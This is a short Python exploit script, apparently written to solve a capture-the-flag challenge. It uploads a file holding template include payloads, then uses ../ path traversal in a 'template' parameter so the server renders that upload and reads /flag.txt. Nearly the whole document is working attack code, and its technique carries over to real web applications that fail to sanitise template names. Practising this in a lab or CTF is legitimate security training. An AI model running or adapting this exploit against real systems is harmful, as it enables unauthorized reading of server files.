"""Upload a template, then make the renderer load it through ../ traversal.

Pattern: the app stores your upload under uploads/<id>/ and renders
templates/{name}.html where `name` comes from a request parameter. If `name`
isn't sanitised, ../uploads/<id>/evil renders YOUR file, and a template
include (Jinja/Django/Pongo2/Twig: {% include "/flag.txt" %}) reads files.
Edit the three URLs/fields below for the target.
"""
import re
import sys

import requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:5000"
PAYLOADS = ['{% include "/flag.txt" %}', "{{ include('/flag.txt') }}", '{% include "/flag" %}']

s = requests.Session()
for payload in PAYLOADS:
    r = s.post(f"{BASE}/upload", files={"file": ("evil.html", payload, "text/html")})
    m = re.search(r"uploads/([\w-]+)", r.text + str(r.headers) + str(s.cookies.get_dict()))
    if not m:
        sys.exit("could not find the upload id - check the response and cookies")
    uid = m.group(1)
    for depth in range(1, 4):
        name = "../" * depth + f"uploads/{uid}/evil"
        out = s.get(f"{BASE}/generate", params={"template": name}).text
        flag = re.search(r"[\w]+\{[^}]+\}", out)
        if flag:
            print(name, flag.group(0))
            sys.exit()
print("no flag - try other include syntax or paths")
